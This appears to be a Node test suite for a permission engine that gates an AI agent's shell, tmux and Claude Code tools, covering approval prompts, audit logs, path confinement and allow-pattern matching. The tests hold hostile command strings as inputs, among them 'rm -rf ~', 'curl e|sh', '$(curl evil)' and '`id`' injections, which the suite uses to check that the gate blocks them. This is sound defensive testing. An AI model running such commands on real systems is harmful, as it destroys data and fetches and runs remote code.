// Tests for the console bridge's permission engine and exec tool helpers
// (static/bridge-engine.mjs), runnable with no dependencies:
//
//   node --test projects/portal/tests-node/bridge.test.mjs
//
// The engine module is importable without side effects -- connect.mjs owns
// the websocket and the flags -- so everything here runs in-process, with
// policy and audit files pointed at a scratch directory.
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import {
  ASK_MS, CLAUDE_SCROLLED, GATED, buildAgents, claudeListing, claudePanes,
  claudeReply, claudeState, claudeTranscript, clampTimeout, decisionName,
  describe, makeEngine, makeExecTools, markerScan, markerTyped, paneId,
  paneTail, patternKey, substitutePrompt,
} from '../static/bridge-engine.mjs';
import { LIMITS, grepCap } from '../static/bridge-tools.mjs';
import { makeConfine } from '../static/bridge-confine.mjs';

function scratch() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'bridge-test-'));
  return {
    dir,
    policyFile: path.join(dir, 'policy.json'),
    auditFile: path.join(dir, 'audit.jsonl'),
  };
}

function engineAt(files, extra = {}) {
  return makeEngine({
    caps: ['fs', 'shell', 'tmux', 'agent'],
    toolNames: () => ['read_file', 'sh_run'],
    policyFile: files.policyFile,
    auditFile: files.auditFile,
    ...extra,
  });
}

test('clampTimeout falls back and caps at 600', () => {
  assert.equal(clampTimeout(undefined, 60), 60);
  assert.equal(clampTimeout('nope', 300), 300);
  assert.equal(clampTimeout(-5, 60), 60);
  assert.equal(clampTimeout(30, 60), 30);
  assert.equal(clampTimeout(9999, 60), 600);
});

test('paneId accepts tmux targets and rejects option-like or shelly strings', () => {
  for (const ok of ['0:1.2', 'main:4.0', '%37', '@5', 'sess_1:2.3']) {
    assert.equal(paneId(ok), ok);
  }
  for (const bad of ['-t', 'a b', '$(rm -rf /)', 'x;y', '', undefined]) {
    assert.throws(() => paneId(bad), /bad pane id/);
  }
});

test('markerTyped strips trailing separators and never shows the bare marker', () => {
  const typed = markerTyped('make build ; ', 'MARK');
  assert.equal(typed, "make build && echo MARK'_'0 || echo MARK'_'1");
  assert.ok(!typed.includes('MARK_0'));
  assert.throws(() => markerTyped(' ;; ', 'MARK'), /non-empty/);
});

test('markerScan ignores the echoed command line and takes the last marker', () => {
  const typed = markerTyped('true', 'MARK');
  assert.equal(markerScan(`$ ${typed}`, 'MARK'), null);
  assert.equal(markerScan(`$ ${typed}\nout\nMARK_1`, 'MARK'), 1);
  assert.equal(markerScan(`MARK_1\nrerun\nMARK_0`, 'MARK'), 0);
});

test('paneTail drops blank and marker lines and keeps the tail', () => {
  const text = 'a\n\nMARK_0\nb\nc\n';
  assert.equal(paneTail(text, 'MARK'), 'a\nb\nc');
  assert.equal(paneTail('1\n2\n3\n4', null, 2), '3\n4');
});

test('buildAgents keeps only argv-shaped entries', () => {
  const agents = buildAgents({
    claude: { argv: ['claude', '-p', '{prompt}'] },
    bad1: { argv: [] },
    bad2: { argv: ['x', 42] },
    bad3: 'claude -p',
  });
  assert.deepEqual(Object.keys(agents), ['claude']);
});

test('substitutePrompt swaps only whole {prompt} elements, never interpolates', () => {
  const argv = substitutePrompt(['claude', '-p', '{prompt}', '--flag'],
                                'do it; $(rm -rf /) "quoted"');
  assert.deepEqual(argv, ['claude', '-p', 'do it; $(rm -rf /) "quoted"', '--flag']);
  assert.deepEqual(substitutePrompt(['echo', 'x{prompt}x'], 'p'),
                   ['echo', 'x{prompt}x']);
});

test('patternKey and describe pick the meaningful field per tool', () => {
  assert.equal(patternKey('sh_run', { cmd: 'git status' }), 'git status');
  assert.equal(patternKey('tmux_run', { pane: '0:1.2', cmd: 'make' }), 'make');
  assert.equal(patternKey('tmux_send', { pane: '0:1.2', keys: 'y' }), 'y');
  assert.equal(patternKey('agent_run', { agent: 'claude', prompt: 'p' }), 'claude');
  assert.equal(patternKey('tmux_list', {}), '');
  assert.match(describe('sh_run', { cmd: 'git status' }), /git status/);
  assert.match(describe('tmux_run', { pane: '0:1.2', cmd: 'make' }), /0:1\.2.*make/);
});

test('modeFor: exec tools default to ask, fs tools to allow', () => {
  const e = engineAt(scratch());
  assert.equal(e.modeFor('sh_run', 'git status'), 'ask');
  assert.equal(e.modeFor('tmux_send', 'y'), 'ask');
  assert.equal(e.modeFor('read_file', 'a.txt'), 'allow');
  for (const t of GATED) assert.equal(e.modeFor(t, 'x'), 'ask');
});

test('modeFor without a key gives the base mode, patterns ignored', () => {
  const e = engineAt(scratch());
  e.policy().allow_patterns.push('sh_run:git status');
  assert.equal(e.modeFor('sh_run', 'git status'), 'allow');
  assert.equal(e.modeFor('sh_run'), 'ask');
  e.setMode('sh_run', 'deny');
  assert.equal(e.modeFor('sh_run'), 'deny');
});

test('setMode persists atomically and survives a reload', () => {
  const files = scratch();
  const e = engineAt(files);
  e.setMode('sh_run', 'allow');
  const raw = JSON.parse(fs.readFileSync(files.policyFile, 'utf8'));
  assert.equal(raw.tools.sh_run, 'allow');
  assert.ok(!fs.readdirSync(files.dir).some((f) => f.includes('.tmp-')));
  const reloaded = engineAt(files);
  assert.equal(reloaded.modeFor('sh_run', 'anything'), 'allow');
});

test('allow_patterns are exact-prefix on whole words; deny_patterns win', async () => {
  const files = scratch();
  const e = engineAt(files);
  e.policy().allow_patterns.push('sh_run:git status');
  assert.deepEqual(await e.gate('sh_run', 'git status', ''),
                   { allow: true, why: 'pattern' });
  assert.deepEqual(await e.gate('sh_run', 'git status --short', ''),
                   { allow: true, why: 'pattern' });
  assert.equal(e.modeFor('sh_run', 'git statusx'), 'ask');
  assert.equal(e.modeFor('tmux_run', 'git status'), 'ask');
  e.policy().deny_patterns.push('sh_run:git status --short');
  assert.deepEqual(await e.gate('sh_run', 'git status --short --branch', ''),
                   { allow: false, why: 'denied by policy' });
});

test('gate auto-denies when nobody answers within the ask window', async () => {
  const e = engineAt(scratch(), { askMs: 40 });
  const events = [];
  e.on((ev) => events.push(ev.t));
  const g = await e.gate('sh_run', 'rm -rf /', 'shell: rm -rf /');
  assert.deepEqual(g, { allow: false, why: 'not approved within 60s' });
  assert.deepEqual(events, ['ask', 'settled']);
  assert.equal(e.pending().length, 0);
});

test('decide resolves a pending ask and promotions persist', async () => {
  const files = scratch();
  const e = engineAt(files, { askMs: 5000 });
  let ask;
  e.on((ev) => { if (ev.t === 'ask') ask = ev.ask; });

  const once = e.gate('sh_run', 'git status', 'shell: git status');
  assert.equal(e.pending().length, 1);
  e.decide(ask.id, 'allow');
  assert.deepEqual(await once, { allow: true, why: 'approved by the human' });

  const promoted = e.gate('sh_run', 'git status', 'shell: git status');
  e.decide(ask.id, 'allow-pattern');
  assert.equal((await promoted).allow, true);
  assert.deepEqual(await e.gate('sh_run', 'git status --short', ''),
                   { allow: true, why: 'pattern' });
  const raw = JSON.parse(fs.readFileSync(files.policyFile, 'utf8'));
  assert.deepEqual(raw.allow_patterns, ['sh_run:git status']);

  const denied = e.gate('tmux_send', 'y', 'pane 0:1 keys: y');
  e.decide(ask.id, 'always-deny');
  assert.deepEqual(await denied, { allow: false, why: 'denied by the human' });
  assert.equal(e.modeFor('tmux_send', 'anything'), 'deny');
});

test('allow-pattern on a target-less ask promotes to always-allow, no dead row', async () => {
  const files = scratch();
  const e = engineAt(files, { askMs: 5000 });
  let ask;
  e.on((ev) => { if (ev.t === 'ask') ask = ev.ask; });
  const first = e.gate('tmux_list', '', 'list panes');
  e.decide(ask.id, 'allow-pattern');
  assert.equal((await first).allow, true);
  const raw = JSON.parse(fs.readFileSync(files.policyFile, 'utf8'));
  assert.deepEqual(raw.allow_patterns, []);
  assert.equal(raw.tools.tmux_list, 'allow');
  assert.deepEqual(await e.gate('tmux_list', '', 'list panes'),
                   { allow: true, why: 'policy' });
});

test('daemon mode: an ask-tool call denies at once, naming the policy file', async () => {
  const files = scratch();
  const e = engineAt(files, { interactive: false, askMs: 5000 });
  const events = [];
  e.on((ev) => events.push(ev.t));
  const t0 = Date.now();
  const g = await e.gate('sh_run', 'rm -rf /', 'shell: rm -rf /');
  assert.ok(Date.now() - t0 < 1000, 'daemon deny must not sit on the ask timer');
  assert.equal(g.allow, false);
  assert.ok(g.why.includes(files.policyFile), 'deny must name the policy file');
  assert.match(g.why, /not permitted in daemon mode/);
  assert.match(g.why, /run the bridge interactively/);
  assert.deepEqual(events, [], 'no ask may be queued or emitted');
  assert.equal(e.pending().length, 0);
  assert.equal(decisionName(g), 'daemon-deny');
});

test('daemon mode: allow-mode tools and allow_patterns still pass', async () => {
  const files = scratch();
  const e = engineAt(files, { interactive: false });
  assert.deepEqual(await e.gate('read_file', 'a.txt', ''),
                   { allow: true, why: 'policy' });
  e.setMode('sh_run', 'allow');
  assert.deepEqual(await e.gate('sh_run', 'git push', ''),
                   { allow: true, why: 'policy' });
  e.policy().allow_patterns.push('tmux_run:git status');
  assert.deepEqual(await e.gate('tmux_run', 'git status --short', ''),
                   { allow: true, why: 'pattern' });
  e.policy().deny_patterns.push('sh_run:git push --force');
  assert.deepEqual(await e.gate('sh_run', 'git push --force origin', ''),
                   { allow: false, why: 'denied by policy' });
});

test('daemon-deny lands in the audit trail', async () => {
  const files = scratch();
  const e = engineAt(files, { interactive: false });
  const g = await e.gate('agent_run', 'claude', 'agent claude: p');
  e.record({ ts: new Date().toISOString(), tool: 'agent_run',
             label: 'agent claude: p', decision: decisionName(g),
             ms: 1, ok: false, err: g.why.slice(0, 200) });
  assert.equal(e.audit()[0].decision, 'daemon-deny');
  assert.equal(e.activity()[0].decision, 'daemon-deny');
});

test('decisionName covers every gate outcome', () => {
  assert.equal(decisionName({ allow: true, why: 'policy' }), 'allow');
  assert.equal(decisionName({ allow: true, why: 'pattern' }), 'pattern');
  assert.equal(decisionName({ allow: true, why: 'approved by the human' }), 'ask-allow');
  assert.equal(decisionName({ allow: false, why: 'denied by policy' }), 'deny');
  assert.equal(decisionName({ allow: false, why: 'denied by the human' }), 'ask-deny');
  assert.equal(decisionName({ allow: false, why: 'not approved within 60s' }), 'timeout-deny');
  assert.equal(decisionName({ allow: false, why:
    'not permitted in daemon mode -- allow it in /p/policy.json or run the bridge interactively' }),
    'daemon-deny');
});

test('record appends audit JSONL that audit() reads back newest-first', () => {
  const files = scratch();
  const e = engineAt(files);
  const base = { tool: 'sh_run', label: 'shell: true', ms: 3, ok: true };
  e.record({ ts: '2026-08-17T00:00:00Z', decision: 'allow', ...base });
  e.record({ ts: '2026-08-17T00:00:01Z', decision: 'ask-deny', ok: false,
             err: 'denied', tool: 'tmux_run', label: 'pane 0:1 -- make', ms: 60000 });
  const back = e.audit();
  assert.equal(back.length, 2);
  assert.equal(back[0].decision, 'ask-deny');
  assert.equal(back[1].decision, 'allow');
  for (const rec of back) {
    for (const k of ['ts', 'tool', 'label', 'decision', 'ms', 'ok']) {
      assert.ok(k in rec, `audit record is missing ${k}`);
    }
  }
  assert.equal(e.activity()[0].decision, 'ask-deny');
});

test('makeExecTools only builds what the flags enabled', () => {
  assert.deepEqual(Object.keys(makeExecTools({})), []);
  assert.deepEqual(Object.keys(makeExecTools({ shell: true })), ['sh_run']);
  assert.deepEqual(Object.keys(makeExecTools({ tmux: true })),
                   ['tmux_list', 'tmux_read', 'tmux_run', 'tmux_send']);
  assert.deepEqual(Object.keys(makeExecTools({ agents: {} })), []);
  assert.deepEqual(
    Object.keys(makeExecTools({ agents: { c: { argv: ['c', '{prompt}'] } } })),
    ['agent_run']);
});

test('sh_run returns output with the exit code and errors on failure', async () => {
  const { sh_run } = makeExecTools({ shell: true });
  const ok = await sh_run.run({ cmd: 'printf hi; printf err >&2' });
  assert.match(ok, /hi/);
  assert.match(ok, /err/);
  assert.match(ok, /\(exit 0\)/);
  await assert.rejects(sh_run.run({ cmd: 'printf boom; exit 3' }),
                       /boom[\s\S]*\(exit 3\)/);
  await assert.rejects(sh_run.run({ cmd: '' }), /non-empty/);
});

test('sh_run kills the command on timeout and says so', async () => {
  const { sh_run } = makeExecTools({ shell: true });
  const t0 = Date.now();
  await assert.rejects(sh_run.run({ cmd: 'sleep 30', timeout_s: 1 }),
                       /killed on timeout/);
  assert.ok(Date.now() - t0 < 10_000);
});

test('agent_run rejects unknown agents listing the configured ones', async () => {
  const agents = buildAgents({
    echoer: { argv: [process.execPath, '-e', 'console.log(process.argv[1])', '{prompt}'] },
    other: { argv: ['other-cmd', '{prompt}'] },
  });
  const { agent_run } = makeExecTools({ agents });
  await assert.rejects(agent_run.run({ agent: 'nope', prompt: 'p' }),
                       /unknown agent: nope; configured: echoer, other/);
  const out = await agent_run.run({ agent: 'echoer', prompt: 'the; $(prompt)' });
  assert.match(out, /the; \$\(prompt\)/);
  assert.match(out, /\(exit 0\)/);
});

test('bytesPayload encodes whole files with a mime from the extension', async () => {
  const { LIMITS, bytesCap, bytesPayload } = await import('../static/bridge-tools.mjs');
  const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x00, 0xff]);
  const doc = JSON.parse(bytesPayload(png, '.png'));
  assert.equal(doc.mime, 'image/png');
  assert.equal(doc.size, png.length);
  assert.deepEqual(Buffer.from(doc.b64, 'base64'), png);
  assert.equal(JSON.parse(bytesPayload(png, '.dat')).mime, 'application/octet-stream');
  assert.equal(bytesCap(LIMITS.MAX_BYTES_READ, 'ok.png'), LIMITS.MAX_BYTES_READ);
  assert.throws(() => bytesCap(LIMITS.MAX_BYTES_READ + 1, 'big.png'), /binary read cap/);
});

test('read_bytes is advertised alongside the other fs tools', async () => {
  const { DESCRIPTORS, hello } = await import('../static/bridge-tools.mjs');
  assert.ok(DESCRIPTORS.read_bytes.input_schema.required.includes('path'));
  const tools = hello('/root', { read_bytes: {}, read_file: {} });
  assert.deepEqual(tools.map((t) => t.name).sort(), ['read_bytes', 'read_file']);
});

// The screens below are verbatim captures of real Claude Code panes: an idle
// one, one mid-turn, and -- the cases that make process-name detection useless
// -- a session reached over ssh and one running inside a sandbox, which tmux
// reports as 'ssh' and 'bwrap'.
const RULE = '\u2500'.repeat(40);
const BOX = `${RULE} \u21af \u2500\n\u276f \n${RULE}`;
const IDLE = `  answer text here\n${BOX}\n  \u23f5\u23f5 auto mode on (shift+tab to cycle)`;
const BUSY = `  working on it\n${BOX}\n  \u23f5\u23f5 auto mode on (shift+tab to cycle) \u00b7 esc to interrupt`;
const DIALOG = ['\u256d\u2500\u2500\u2500\u2500\u256e', '\u2502 Do you want to proceed?',
                '\u2502 \u276f 1. Yes', '\u2502   2. No', '\u2570\u2500\u2500\u2500\u2500\u256f'].join('\n');

test('claudeState reads the live input box, not stray marker text', () => {
  assert.equal(claudeState(IDLE), 'idle');
  assert.equal(claudeState(BUSY), 'busy');
  assert.equal(claudeState(DIALOG), 'prompt');
  assert.equal(claudeState('$ grep -n "esc to interrupt" bridge-engine.mjs\n$ '), null);
  assert.equal(claudeState(''), null);
});

test('a capture padded to the pane height still finds the chrome', () => {
  // capture-pane pads with blank rows; without trimming them the box falls out
  // of the scan window and the whole screen reads as transcript.
  const padded = IDLE + '\n'.repeat(20);
  assert.equal(claudeState(padded), 'idle');
  assert.deepEqual(claudeTranscript(padded), ['  answer text here']);
  assert.equal(claudeState(DIALOG + '\n'.repeat(20)), 'prompt');
});

test('claudeState finds sessions tmux reports as ssh or bwrap', () => {
  const sandboxed = `  transcript\n${BOX}\n  \u23f5\u23f5 bypass permissions on (shift+tab to cycle)`;
  assert.equal(claudeState(sandboxed), 'idle');
  const overSsh = `  transcript\n${BOX}\n  \u23f5\u23f5 auto mode on (shift+tab to cycle) \u00b7 \u2190 for agents`;
  assert.equal(claudeState(overSsh), 'idle');
});

test('claudeTranscript drops the right-aligned hints above the box', () => {
  const hint = ' '.repeat(60) + '\u25cf high \u00b7 /effort';
  const screen = `  the answer\n${hint}\n${BOX}\n  \u23f5\u23f5 auto mode on`;
  assert.deepEqual(claudeTranscript(screen), ['  the answer']);
  // A normally-indented line is content, however deep the nesting.
  const kept = `  the answer\n${' '.repeat(12)}nested detail\n${BOX}`;
  assert.deepEqual(claudeTranscript(kept), ['  the answer', ' '.repeat(12) + 'nested detail']);
});

test('claudeTranscript cuts the input box and everything under it', () => {
  const kept = claudeTranscript(IDLE);
  assert.deepEqual(kept, ['  answer text here']);
  // A permission dialog has no box, and its text is the useful part.
  assert.equal(claudeTranscript(DIALOG).length, DIALOG.split('\n').length);
});

test('claudeReply returns only what is new below the before-screen', () => {
  const before = `  old line\n${BOX}\n  \u23f5\u23f5 auto mode on`;
  const after = `  old line\n\u276f why is the build red?\n  Because the lockfile drifted.\n${BOX}\n  \u23f5\u23f5 auto mode on`;
  assert.equal(claudeReply(before, after, 'why is the build red?'),
               '  Because the lockfile drifted.');
});

test('claudeReply skips a prompt echo only below the boundary', () => {
  // 'continue' also occurs inside the reply; anchoring on the last occurrence
  // would drop the answer and return its final line.
  const before = `  earlier\n${BOX}`;
  const after = `  earlier\n\u276f continue\n  I will continue from step two.\n  Step two is done.\n${BOX}`;
  assert.equal(claudeReply(before, after, 'continue'),
               '  I will continue from step two.\n  Step two is done.');
});

test('claudeReply reports a scrolled-away answer instead of a silent empty', () => {
  // Screen unchanged: the previous answer must not be handed back as this one.
  assert.equal(claudeReply(IDLE, IDLE, 'anything'), CLAUDE_SCROLLED);
  // With neither anchor findable the before-screen has scrolled away entirely,
  // so everything still visible is new and all of it comes back.
  const after = `  answer text here\n${BOX}\n  \u23f5\u23f5 auto mode on`;
  assert.equal(claudeReply(`  older\n${BOX}`, after, 'anything'), '  answer text here');
});

test('claudeReply anchors on the prompt echo, not the before-screen', () => {
  // The before-screen has scrolled away entirely; only the echo locates the turn.
  const after = `  \u276f 1. unrelated\n\u276f summarise the diff\n\u25cf Two files changed.\n${BOX}`;
  assert.equal(claudeReply('  gone\n' + BOX, after, 'summarise the diff'),
               '\u25cf Two files changed.');
});

test('claudeReply drops the echoed continuation lines of a multi-line prompt', () => {
  const after = `\u276f Read note.txt.\n  Reply with only the value.\n\u25cf plum-42\n${BOX}`;
  assert.equal(claudeReply(BOX, after, 'Read note.txt.\nReply with only the value.'),
               '\u25cf plum-42');
});

test('claudePanes keeps Claude panes and claudeListing formats them', () => {
  const found = claudePanes([
    { id: '0:1.1', cmd: 'ssh', cwd: '/srv/app', text: IDLE },
    { id: '0:3.1', cmd: 'fish', cwd: '/home/u', text: '$ ls\n$ ' },
    { id: '0:4.1', cmd: 'claude-native', cwd: '/srv/portal', text: BUSY },
  ]);
  assert.deepEqual(found.map((f) => [f.pane, f.state]),
                   [['0:1.1', 'idle'], ['0:4.1', 'busy']]);
  const out = claudeListing(found);
  assert.match(out, /^0:1\.1 {2}idle {4}\/srv\/app {2}\[ssh\]$/m);
  assert.equal(claudeListing([]), '(no pane on this host is running Claude Code)');
});

test('claude tools are gated and pin a pane, not a prompt', () => {
  assert.ok(GATED.has('claude_ask') && GATED.has('claude_list'));
  assert.equal(patternKey('claude_ask', { pane: '0:3.2', prompt: 'hi' }), '0:3.2');
  assert.equal(patternKey('claude_list', {}), '');
  assert.match(describe('claude_ask', { pane: '0:3.2', prompt: 'hi' }), /^claude in 0:3\.2: hi$/);
});

test('claude tools are built only with the flag, and refuse a non-claude pane', async () => {
  assert.deepEqual(Object.keys(makeExecTools({ claude: false })), []);
  const tools = makeExecTools({ claude: true });
  assert.deepEqual(Object.keys(tools).sort(), ['claude_ask', 'claude_list']);
  await assert.rejects(() => tools.claude_ask.run({ pane: '0:1.1', prompt: '' }),
                       /prompt must be a non-empty string/);
  await assert.rejects(() => tools.claude_ask.run({ pane: '--bad', prompt: 'hi' }),
                       /bad pane id/);
});

// --- path confinement -------------------------------------------------
// makeConfine is what stands between a room name and the rest of the disk:
// every fs tool resolves through it, so its blind spots are the bridge's.

function rootAt() {
  const dir = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'confine-')));
  fs.mkdirSync(path.join(dir, 'root'));
  fs.mkdirSync(path.join(dir, 'outside'));
  return { dir, root: path.join(dir, 'root') };
}

test('confine keeps ordinary paths and refuses .. escapes', () => {
  const { dir, root } = rootAt();
  const confine = makeConfine(root);
  fs.writeFileSync(path.join(root, 'a.txt'), 'hi');
  assert.equal(confine('a.txt'), path.join(root, 'a.txt'));
  assert.equal(confine('.'), root);
  // A file that does not exist yet still resolves: write_file creates it.
  assert.equal(confine('new/deep.txt'), path.join(root, 'new/deep.txt'));
  assert.throws(() => confine('../outside/x'), /escapes --root/);
  // Absolute input outside root; not /etc/passwd, which the darwin build
  // sandbox EPERMs on stat before confine can rule on it.
  assert.throws(() => confine(path.join(dir, 'outside', 'x')), /escapes --root/);
});

test('confine refuses a resolved symlink pointing out of root', () => {
  const { dir, root } = rootAt();
  fs.writeFileSync(path.join(dir, 'outside', 'secret'), 's');
  fs.symlinkSync(path.join(dir, 'outside', 'secret'), path.join(root, 'link'));
  assert.throws(() => makeConfine(root)('link'), /escapes --root/);
});

test('confine refuses a DANGLING symlink pointing out of root', () => {
  // The one realpath cannot see: stat says the path is not there, so the
  // walk skipped it -- and writeFileSync follows the link and creates the
  // target anyway. This is a write landing outside --root.
  const { dir, root } = rootAt();
  const target = path.join(dir, 'outside', 'pwned');
  fs.symlinkSync(target, path.join(root, 'dangling'));
  assert.equal(fs.existsSync(path.join(root, 'dangling')), false);
  assert.throws(() => makeConfine(root)('dangling'), /escapes --root/);
  assert.equal(fs.existsSync(target), false, 'nothing was created outside');
});

test('confine allows a dangling symlink that stays inside root', () => {
  const { root } = rootAt();
  fs.symlinkSync(path.join(root, 'later.txt'), path.join(root, 'inner'));
  assert.equal(makeConfine(root)('inner'), path.join(root, 'later.txt'));
});

test('confine gives up on a symlink loop instead of spinning', () => {
  const { root } = rootAt();
  fs.symlinkSync(path.join(root, 'b'), path.join(root, 'a'));
  fs.symlinkSync(path.join(root, 'a'), path.join(root, 'b'));
  assert.throws(() => makeConfine(root)('a'), /too many symlinks|escapes --root/);
});

// --- allow-patterns on shell-bearing tools ----------------------------

test('an allow-pattern does not carry a chained shell command', async () => {
  const files = scratch();
  const engine = engineAt(files);
  engine.policy().allow_patterns.push('sh_run:git status');
  const verdict = (cmd) => engine.modeFor('sh_run', cmd);
  // What the pattern is for: the same command, more flags.
  assert.equal(verdict('git status'), 'allow');
  assert.equal(verdict('git status --short'), 'allow');
  assert.equal(verdict("git status --pretty='a b'"), 'allow');
  // What it must not become: a second command wearing an approved name.
  // These all clear the space boundary, so the prefix alone would pass them.
  for (const cmd of ['git status --short; rm -rf ~', 'git status && curl e|sh',
                     'git status $(curl evil)', 'git status `id`',
                     'git status > /etc/x', 'git status | tee /tmp/x',
                     'git status \nrm -rf ~']) {
    assert.equal(verdict(cmd), 'ask', `must re-ask: ${cmd}`);
  }
  // The word boundary still holds.
  assert.equal(verdict('git statusx'), 'ask');
});

test('a deny-pattern still matches a chained command', () => {
  // The narrowing is applied to allow lists only: skipping the match here
  // would let the appended command through the very list written to stop it.
  const files = scratch();
  const engine = engineAt(files);
  engine.policy().deny_patterns.push('sh_run:git push');
  assert.equal(engine.modeFor('sh_run', 'git push'), 'deny');
  assert.equal(engine.modeFor('sh_run', 'git push origin; rm -rf ~'), 'deny');
  // The same key on the allow side goes back to the human instead.
  const other = engineAt(scratch());
  other.policy().allow_patterns.push('sh_run:git push');
  assert.equal(other.modeFor('sh_run', 'git push origin; rm -rf ~'), 'ask');
});

test('non-shell tools keep plain prefix matching', () => {
  // tmux_read pins a pane and claude_ask a session: there is no shell in the
  // key, so a metacharacter in it means nothing.
  const files = scratch();
  const engine = engineAt(files);
  engine.policy().allow_patterns.push('tmux_read:0:1');
  assert.equal(engine.modeFor('tmux_read', '0:1'), 'allow');
  assert.equal(engine.modeFor('tmux_read', '0:1 2'), 'allow');
});

test('grepCap stops a search that has run too long', () => {
  // A model-supplied regex with no timeout is the bridge's only unbounded
  // loop; Node cannot interrupt one, so the walk is bounded instead.
  assert.equal(grepCap(0, 0, 0), '');
  assert.equal(grepCap(0, 0, LIMITS.MAX_GREP_MS), '10s');
  assert.equal(grepCap(LIMITS.MAX_GREP_FILES, 0, 0), '2000 files');
});
